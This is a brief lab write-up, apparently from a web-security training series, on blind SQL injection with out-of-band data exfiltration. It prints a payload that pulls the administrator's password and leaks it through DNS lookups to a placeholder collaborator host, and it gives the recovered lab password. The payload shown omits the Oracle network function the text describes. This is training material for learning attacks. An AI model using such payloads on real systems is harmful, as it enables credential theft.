# Lab 17 — SQL Injection: Blind SQL injection with out-of-band data exfiltration

**Level:** Practitioner | **Status:** Solved

## Payload

```
'||(SELECT password FROM users WHERE username='administrator')||'.COLLABORATOR-ID.oastify.com
```

Delivered via an Oracle network function that forces DNS resolution of the built string.

## Why it worked

Concatenating the extracted value directly into the hostname being resolved means the DNS/HTTP interaction log *contains* the stolen data as part of the hostname — no bit-by-bit binary search needed at all.

## Extra context

**Password recovered:** `rhjdb4lv53i29akc7e9w`.

---

[← Lab 16](./lab-16.md) · [All SQL injection labs](./README.md) · [Lab 18 →](./lab-18.md)
